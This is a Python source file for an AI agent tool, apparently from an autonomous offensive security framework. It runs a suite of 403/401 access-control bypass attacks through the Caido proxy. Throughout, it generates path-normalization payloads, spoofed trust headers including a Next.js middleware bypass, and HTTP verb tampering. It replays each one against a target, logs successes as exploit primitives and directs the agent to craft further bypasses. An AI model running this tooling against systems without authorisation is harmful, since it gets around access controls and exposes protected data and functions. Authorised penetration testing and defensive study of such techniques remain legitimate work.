"""Autonomous 403 Forbidden & Access Denied Bypass Engine.

Executes a 4-Quadrant mutation suite against endpoints returning HTTP 403 / 401 / Access Denied:
1. Path Normalization & Routing Desyncs (trailing dots, semicolons, dot-segments, double slashes).
2. Reverse Proxy & Trust Header Spoofing (X-Original-URL, X-Rewrite-URL, X-Forwarded-For).
3. HTTP Verb Tampering & Method Overrides (POST, HEAD, OPTIONS, X-HTTP-Method-Override).
4. Client Context Injection (Origin, Referer, X-Requested-With, Accept headers).
"""

from __future__ import annotations

import json
import logging
from typing import Any, Literal
from urllib.parse import urlsplit, urlunsplit

from agents import RunContextWrapper, function_tool

from metis.tools.primitives.tools import add_primitive
from metis.tools.proxy import caido_api
from metis.tools.proxy.tools import _call as _caido_call
from metis.tools.proxy.tools import _ctx_client


logger = logging.getLogger(__name__)


def _generate_path_mutations(path: str) -> list[dict[str, Any]]:
    """Generate Quadrant 1 path normalization mutations."""
    mutations: list[dict[str, Any]] = []
    clean_path = path if path.startswith("/") else f"/{path}"
    norm = clean_path.rstrip("/")
    if not norm:
        norm = "/"

    # 1. Trailing slash and dot variations
    if not clean_path.endswith("/"):
        mutations.append({
            "name": "trailing_slash",
            "category": "path_normalization",
            "path": f"{clean_path}/",
            "description": "Appends trailing slash to test routing boundary normalization.",
        })
    mutations.append({
        "name": "trailing_dot",
        "category": "path_normalization",
        "path": f"{norm}/.",
        "description": "Appends dot segment to resolve path to self while evading regex rules.",
    })
    mutations.append({
        "name": "trailing_dot_slash",
        "category": "path_normalization",
        "path": f"{norm}/./",
        "description": "Appends dot-slash segment to trigger backend directory normalization.",
    })
    mutations.append({
        "name": "double_slash_prefix",
        "category": "path_normalization",
        "path": f"//{clean_path.lstrip('/')}",
        "description": "Uses double leading slashes to desync proxy path prefix checks.",
    })
    mutations.append({
        "name": "double_slash_internal",
        "category": "path_normalization",
        "path": clean_path.replace("/", "//", 2),
        "description": "Injects internal double slashes to bypass strict URL filters.",
    })

    # 2. Semicolon & Matrix URI parameters (Spring Boot / Tomcat / Pivotal)
    mutations.append({
        "name": "semicolon_suffix",
        "category": "path_normalization",
        "path": f"{clean_path};",
        "description": "Appends semicolon delimiter to bypass WAF path matching (Spring/Tomcat).",
    })
    mutations.append({
        "name": "matrix_param",
        "category": "path_normalization",
        "path": f"{clean_path};foo=bar",
        "description": "Appends matrix parameter to strip query/path validation.",
    })

    parts = [p for p in clean_path.split("/") if p]
    if len(parts) > 1:
        mutations.append({
            "name": "matrix_middle_segment",
            "category": "path_normalization",
            "path": f"/{parts[0]};/{'/'.join(parts[1:])}",
            "description": "Inserts semicolon matrix delimiter after first path segment.",
        })

    # 3. Extension manipulation
    mutations.extend(
        {
            "name": f"extension_suffix_{ext.lstrip('.')}",
            "category": "path_normalization",
            "path": f"{clean_path}{ext}",
            "description": f"Appends {ext} extension to test content negotiation desync.",
        }
        for ext in (".json", ".html", ".action")
        if not clean_path.endswith(ext)
    )

    # 4. Dot-segment URL encoding (%2e)
    mutations.append({
        "name": "url_encoded_dot_prefix",
        "category": "path_normalization",
        "path": f"/%2e{clean_path}",
        "description": "Prepends URL-encoded dot segment to evade exact path matching.",
    })
    if len(parts) > 0:
        segment_path = (
            f"/{parts[0]}/%2e/{'/'.join(parts[1:])}"
            if len(parts) > 1
            else f"/%2e/{parts[0]}"
        )
        mutations.append({
            "name": "url_encoded_dot_segment",
            "category": "path_normalization",
            "path": segment_path,
            "description": "Injects URL-encoded dot-slash sequence into path.",
        })

    # 5. Whitespace and URL-encoded control characters
    mutations.append({
        "name": "url_encoded_space_suffix",
        "category": "path_normalization",
        "path": f"{clean_path}%20",
        "description": "Appends URL-encoded space to evade strict equality checks.",
    })
    mutations.append({
        "name": "url_encoded_tab_suffix",
        "category": "path_normalization",
        "path": f"{clean_path}%09",
        "description": "Appends URL-encoded tab character.",
    })

    # 6. Dummy traversal prefix
    mutations.append({
        "name": "traversal_prefix",
        "category": "path_normalization",
        "path": f"/metis_probe/..{clean_path}",
        "description": "Prepends dummy directory traversal to desync reverse proxy normalization.",
    })

    # 7. Case toggling (IIS / Windows / Case-insensitive routers)
    if any(c.isalpha() for c in parts[-1] if parts):
        last = parts[-1]
        toggled_last = last.swapcase()
        case_path = "/" + "/".join([*parts[:-1], toggled_last])
        mutations.append({
            "name": "case_toggled_route",
            "category": "path_normalization",
            "path": case_path,
            "description": "Toggles letter casing for case-insensitive routers (IIS/ASP.NET).",
        })

    # 8. Null-byte truncation and Spring matrix traversal
    mutations.append({
        "name": "null_byte_suffix",
        "category": "path_normalization",
        "path": f"{clean_path}%00",
        "description": "Appends URL-encoded null byte to truncate path validation filters.",
    })
    mutations.append({
        "name": "spring_matrix_traversal",
        "category": "path_normalization",
        "path": f"{clean_path}/..;{clean_path}",
        "description": "Spring Boot matrix path traversal desync (CVE-2020-5410).",
    })
    mutations.append({
        "name": "double_encoded_dot_traversal",
        "category": "path_normalization",
        "path": f"/%252e%252e{clean_path}",
        "description": "Double URL-encoded dot-dot traversal to bypass WAF path checks.",
    })
    mutations.append({
        "name": "overlong_utf8_slash",
        "category": "path_normalization",
        "path": f"/%c0%af{clean_path.lstrip('/')}",
        "description": "Overlong UTF-8 encoded slash to desynchronize reverse proxy decoders.",
    })

    return mutations


def _generate_header_mutations(path: str) -> list[dict[str, Any]]:
    """Generate Quadrant 2 reverse proxy and trust spoofing headers."""
    clean_path = path if path.startswith("/") else f"/{path}"
    return [
        {
            "name": "x_original_url",
            "category": "proxy_trust_spoofing",
            "use_root_path": True,
            "headers": {"X-Original-URL": clean_path},
            "description": "Passes restricted route via X-Original-URL while targeting /.",
        },
        {
            "name": "x_rewrite_url",
            "category": "proxy_trust_spoofing",
            "use_root_path": True,
            "headers": {"X-Rewrite-URL": clean_path},
            "description": "Passes restricted route via X-Rewrite-URL while targeting /.",
        },
        {
            "name": "x_override_url",
            "category": "proxy_trust_spoofing",
            "use_root_path": True,
            "headers": {"X-Override-URL": clean_path},
            "description": "Passes restricted route via X-Override-URL header.",
        },
        {
            "name": "x_forwarded_for_loopback",
            "category": "proxy_trust_spoofing",
            "headers": {"X-Forwarded-For": "127.0.0.1"},
            "description": "Spoofs client origin IP to 127.0.0.1 via X-Forwarded-For.",
        },
        {
            "name": "x_forwarded_for_localhost",
            "category": "proxy_trust_spoofing",
            "headers": {"X-Forwarded-For": "localhost"},
            "description": "Spoofs client origin to localhost via X-Forwarded-For.",
        },
        {
            "name": "x_real_ip_loopback",
            "category": "proxy_trust_spoofing",
            "headers": {"X-Real-IP": "127.0.0.1"},
            "description": "Spoofs client IP to 127.0.0.1 via X-Real-IP.",
        },
        {
            "name": "x_custom_ip_authorization",
            "category": "proxy_trust_spoofing",
            "headers": {"X-Custom-IP-Authorization": "127.0.0.1"},
            "description": "Supplies loopback IP to X-Custom-IP-Authorization.",
        },
        {
            "name": "true_client_ip_loopback",
            "category": "proxy_trust_spoofing",
            "headers": {"True-Client-IP": "127.0.0.1"},
            "description": "Supplies loopback IP to True-Client-IP (Cloudflare/Akamai header).",
        },
        {
            "name": "x_client_ip_loopback",
            "category": "proxy_trust_spoofing",
            "headers": {"X-Client-IP": "127.0.0.1"},
            "description": "Supplies loopback IP to X-Client-IP.",
        },
        {
            "name": "client_ip_loopback",
            "category": "proxy_trust_spoofing",
            "headers": {"Client-IP": "127.0.0.1"},
            "description": "Supplies loopback IP to Client-IP.",
        },
        {
            "name": "x_forwarded_host_localhost",
            "category": "proxy_trust_spoofing",
            "headers": {"X-Forwarded-Host": "localhost"},
            "description": "Spoofs internal routing via X-Forwarded-Host.",
        },
        {
            "name": "x_host_loopback",
            "category": "proxy_trust_spoofing",
            "headers": {"X-Host": "127.0.0.1"},
            "description": "Spoofs internal host header via X-Host.",
        },
        {
            "name": "x_forwarded_proto_https",
            "category": "proxy_trust_spoofing",
            "headers": {"X-Forwarded-Proto": "https", "X-Forwarded-Scheme": "https"},
            "description": "Spoofs secure scheme to bypass protocol restriction filters.",
        },
        {
            "name": "nextjs_middleware_subrequest_single",
            "category": "proxy_trust_spoofing",
            "headers": {"x-middleware-subrequest": "1"},
            "description": "Next.js middleware authentication bypass (CVE-2025-29927).",
        },
        {
            "name": "nextjs_middleware_subrequest_chain",
            "category": "proxy_trust_spoofing",
            "headers": {"x-middleware-subrequest": "1, 1"},
            "description": "Next.js middleware subrequest chain bypass.",
        },
        {
            "name": "nextjs_invoke_path",
            "category": "proxy_trust_spoofing",
            "headers": {"x-invoke-path": clean_path},
            "description": "Next.js internal action routing invoke-path bypass.",
        },
        {
            "name": "nextjs_middleware_prefetch",
            "category": "proxy_trust_spoofing",
            "headers": {"x-middleware-prefetch": "1"},
            "description": "Next.js middleware prefetch evaluation mode bypass.",
        },
        {
            "name": "x_forwarded_prefix_root",
            "category": "proxy_trust_spoofing",
            "headers": {"X-Forwarded-Prefix": "/"},
            "description": "Spring / reverse proxy route prefix desynchronization.",
        },
        {
            "name": "hop_by_hop_connection_smuggle",
            "category": "proxy_trust_spoofing",
            "headers": {"Connection": "close, X-Forwarded-For", "X-Forwarded-For": "127.0.0.1"},
            "description": "Hop-by-hop header removal desynchronization across upstream proxies.",
        },
    ]


def _generate_verb_mutations(method: str) -> list[dict[str, Any]]:
    """Generate Quadrant 3 HTTP verb tampering and method overrides."""
    upper_method = method.upper()
    candidate_verbs = ["POST", "HEAD", "OPTIONS", "PUT", "PATCH", "TRACE"]

    mutations: list[dict[str, Any]] = [
        {
            "name": f"method_{v.lower()}",
            "category": "verb_tampering",
            "method": v,
            "description": f"Shifts HTTP method from {upper_method} to {v}.",
        }
        for v in candidate_verbs
        if v != upper_method
    ]

    mutations.extend([
        {
            "name": "override_header_post_to_get",
            "category": "verb_tampering",
            "method": "POST",
            "headers": {"X-HTTP-Method-Override": "GET"},
            "description": "Sends POST with X-HTTP-Method-Override: GET.",
        },
        {
            "name": "override_header_post_to_put",
            "category": "verb_tampering",
            "method": "POST",
            "headers": {"X-HTTP-Method-Override": "PUT"},
            "description": "Sends POST with X-HTTP-Method-Override: PUT.",
        },
        {
            "name": "override_param_method_get",
            "category": "verb_tampering",
            "method": "POST",
            "query_override": "_method=GET",
            "description": "Sends POST with _method=GET query override parameter.",
        },
    ])

    return mutations


def _generate_context_mutations(full_url: str) -> list[dict[str, Any]]:
    """Generate Quadrant 4 client context and header injection mutations."""
    parsed = urlsplit(full_url)
    origin = f"{parsed.scheme}://{parsed.netloc}"
    return [
        {
            "name": "xml_http_request",
            "category": "client_context",
            "headers": {"X-Requested-With": "XMLHttpRequest"},
            "description": "Injects AJAX context header X-Requested-With: XMLHttpRequest.",
        },
        {
            "name": "origin_and_referer",
            "category": "client_context",
            "headers": {
                "Origin": origin,
                "Referer": f"{origin}/",
            },
            "description": "Simulates legitimate same-origin browser request.",
        },
        {
            "name": "accept_json_negotiation",
            "category": "client_context",
            "headers": {
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json",
            },
            "description": "Forces JSON content negotiation to bypass HTML-only 403 filters.",
        },
        {
            "name": "accept_wildcard",
            "category": "client_context",
            "headers": {"Accept": "*/*"},
            "description": "Relaxes Accept header to wildcard */*.",
        },
    ]


@function_tool(strict_mode=False)
async def test_403_bypass(  # noqa: PLR0915
    ctx: RunContextWrapper,
    request_id: str,
    target_path: str | None = None,
    probe_depth: Literal["standard", "deep"] = "deep",
    custom_headers: dict[str, str] | None = None,
    custom_paths: list[str] | None = None,
) -> str:
    """Execute the 4-Quadrant Bypass Suite against an endpoint returning HTTP 403 / 401.

    Systematically tests 25-35 targeted mutations across:
    1. Path Normalization Desyncs (trailing dots, semicolons, dot-segments, case toggling).
    2. Reverse Proxy & Trust Header Spoofing (X-Original-URL, X-Rewrite-URL, X-Forwarded-For).
    3. HTTP Verb Tampering & Method Overrides (POST, HEAD, OPTIONS, X-HTTP-Method-Override).
    4. Client Context Injection (Origin, Referer, X-Requested-With, Accept headers).
    5. Custom Hypotheses: Also evaluates any LLM-hypothesized ``custom_headers`` or
       ``custom_paths`` (discovered via source maps, reconnaissance, or API schema analysis).

    Any mutation that transitions the status code from 403/401 to 200/201/204/302 is automatically
    isolated, verified, and recorded as an ``acl_path_bypass`` exploit primitive.

    Args:
        ctx: Agent run context containing Caido client.
        request_id: Caido request ID (from ``list_requests``) of the denied endpoint.
        target_path: Optional explicit path to probe (defaults to the captured request path).
        probe_depth: Depth of mutations (``"standard"`` runs top 15 vectors, ``"deep"`` runs all).
        custom_headers: Optional dictionary of LLM-hypothesized headers to test
            (e.g. ``{"X-Tenant-Id": "1", "X-Custom-Auth": "admin"}``).
        custom_paths: Optional list of alternate paths or internal aliases to probe
            (e.g. ``["/api/v2/admin", "/internal/admin"]``).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    async def _do_bypass(caido_client: Any) -> dict[str, Any] | None:  # noqa: PLR0912, PLR0915
        orig = await caido_api.get_request_with_client(caido_client, request_id, part="request")
        if orig is None or orig.request.raw is None:
            return None

        raw_str = orig.request.raw.decode("utf-8", errors="replace")
        components = caido_api.parse_raw_request(raw_str)
        orig_method = components["method"].upper()
        full_url = caido_api.full_url_from_components(orig.request, components, {})
        parsed_url = urlsplit(full_url)
        path = (target_path or parsed_url.path or "/").strip()
        orig_headers = dict(components["headers"])
        orig_body = components["body"] or ""

        # Send baseline request to verify starting status
        b_conn, b_raw = caido_api.build_raw_request(
            method=orig_method,
            url=full_url,
            headers=orig_headers,
            body=orig_body,
        )
        base_rep = await caido_api.replay_send_raw(caido_client, raw=b_raw, connection=b_conn)
        base_parsed = caido_api.parse_raw_response(base_rep.get("response_raw")) or {}
        base_status = int(base_parsed.get("status_code") or 0)
        base_length = int(base_parsed.get("length") or 0)

        # Assemble the mutation suite across all 4 quadrants
        path_muts = _generate_path_mutations(path)
        header_muts = _generate_header_mutations(path)
        verb_muts = _generate_verb_mutations(orig_method)
        context_muts = _generate_context_mutations(full_url)

        if probe_depth == "standard":
            active_mutations = (
                path_muts[:6]
                + header_muts[:5]
                + verb_muts[:3]
                + context_muts[:2]
            )
        else:
            active_mutations = path_muts + header_muts + verb_muts + context_muts

        # Inject any custom agent-hypothesized mutations
        if custom_headers:
            for h_key, h_val in custom_headers.items():
                active_mutations.append({
                    "name": f"llm_custom_header_{h_key.lower().replace('-', '_')}",
                    "category": "custom_llm_hypothesis",
                    "headers": {h_key: h_val},
                    "description": f"Custom header hypothesized by LLM agent: {h_key}: {h_val}",
                })
            if len(custom_headers) > 1:
                active_mutations.append({
                    "name": "llm_custom_headers_combined",
                    "category": "custom_llm_hypothesis",
                    "headers": dict(custom_headers),
                    "description": (
                        f"Combined custom headers hypothesized by LLM agent "
                        f"({len(custom_headers)} headers)"
                    ),
                })

        if custom_paths:
            for cp in custom_paths:
                clean_cp = cp if cp.startswith("/") else f"/{cp}"
                active_mutations.append({
                    "name": f"llm_custom_path_{clean_cp.strip('/').replace('/', '_') or 'root'}",
                    "category": "custom_llm_hypothesis",
                    "path": clean_cp,
                    "description": f"Custom alternate path hypothesized by LLM agent: {clean_cp}",
                })

        bypasses_found: list[dict[str, Any]] = []
        tested_records: list[dict[str, Any]] = []

        for mut in active_mutations:
            mut_path = mut.get("path")
            if mut.get("use_root_path"):
                mut_path = "/"
            target_p = mut_path if mut_path is not None else path

            q_override = mut.get("query_override")
            mut_query = parsed_url.query
            if q_override:
                mut_query = f"{mut_query}&{q_override}" if mut_query else q_override

            mut_url = urlunsplit((
                parsed_url.scheme,
                parsed_url.netloc,
                target_p,
                mut_query,
                parsed_url.fragment,
            ))

            mut_headers = dict(orig_headers)
            if "headers" in mut:
                mut_headers.update(mut["headers"])

            mut_method = mut.get("method", orig_method)

            m_conn, m_raw = caido_api.build_raw_request(
                method=mut_method,
                url=mut_url,
                headers=mut_headers,
                body=orig_body,
            )
            m_rep = await caido_api.replay_send_raw(caido_client, raw=m_raw, connection=m_conn)
            m_parsed = caido_api.parse_raw_response(m_rep.get("response_raw")) or {}
            m_status = int(m_parsed.get("status_code") or 0)
            m_length = int(m_parsed.get("length") or 0)
            m_body = str(m_parsed.get("body") or "")

            record_entry = {
                "name": mut["name"],
                "category": mut["category"],
                "description": mut["description"],
                "method": mut_method,
                "url": mut_url,
                "headers_injected": mut.get("headers"),
                "status_code": m_status,
                "length": m_length,
                "request_id": m_rep.get("request_id"),
            }
            tested_records.append(record_entry)

            # Check for access transition (200/201/204 or redirect)
            is_success = (200 <= m_status < 300) or (
                m_status in (301, 302, 307, 308) and m_status != base_status
            )
            is_meaningful_diff = abs(m_length - base_length) > 50 or m_status != base_status

            if base_status in (401, 403, 404, 429) and is_success and is_meaningful_diff:
                location_hdr = m_parsed.get("headers", {}).get("location", "")
                if "login" in location_hdr.lower() or (
                    "auth" in location_hdr.lower() and m_status in (301, 302)
                ):
                    continue

                bypass_entry = {
                    "technique": mut["name"],
                    "category": mut["category"],
                    "description": mut["description"],
                    "status_transition": f"{base_status} -> {m_status}",
                    "effective_method": mut_method,
                    "effective_url": mut_url,
                    "injected_headers": mut.get("headers"),
                    "length_delta": m_length - base_length,
                    "request_id": m_rep.get("request_id"),
                    "sample_body_preview": m_body[:300],
                }
                bypasses_found.append(bypass_entry)

                add_primitive(
                    primitive_type="acl_path_bypass",
                    value=f"{mut_method} {mut_url}",
                    source_surface=path,
                    description=(
                        f"403 Access bypass via {mut['name']} ({mut['category']}): "
                        f"{base_status} -> {m_status}"
                    ),
                    http_exchange_id=m_rep.get("request_id"),
                )

        best_bypass = bypasses_found[0] if bypasses_found else None

        return {
            "success": True,
            "target_path": path,
            "baseline_status": base_status,
            "baseline_length": base_length,
            "total_mutations_evaluated": len(tested_records),
            "bypasses_confirmed_count": len(bypasses_found),
            "bypasses": bypasses_found,
            "best_bypass": best_bypass,
            "summary": (
                f"403 Bypass Suite completed: {len(bypasses_found)} working bypass(es) discovered "
                f"across {len(tested_records)} tested mutations on '{path}'."
                if bypasses_found
                else (
                    f"403 Bypass Suite completed: Standard automated mutations did not bypass "
                    f"the 403 on '{path}'. Synthesize custom application-specific bypass "
                    "hypotheses (e.g. headers or routing aliases harvested from source maps, "
                    "or alternate auth schemes) using custom_headers/custom_paths or "
                    "repeat_request."
                )
            ),
            "recommendations_for_agent": (
                [
                    "Inspect frontend JS / Source Maps (via harvest_source_maps) for internal "
                    "headers (e.g. X-Tenant-Id, X-Internal-Token) or alternate endpoints.",
                    "Formulate target-specific bypass vectors and re-run "
                    "test_403_bypass(custom_headers=..., custom_paths=...) or replay_request.",
                    "If this is a hardened central gateway, pivot testing budget to "
                    "un-chokepointed edges per Chokepoint Pivot Protocol.",
                ]
                if not bypasses_found
                else []
            ),
        }

    try:
        res = await _caido_call(client, _do_bypass)
    except Exception as exc:
        logger.exception("test_403_bypass error")
        return json.dumps({"success": False, "error": f"test_403_bypass failed: {exc!s}"})

    if res is None:
        return json.dumps({"success": False, "error": f"Request {request_id} not found in Caido"})

    return json.dumps(res, ensure_ascii=False, default=str)
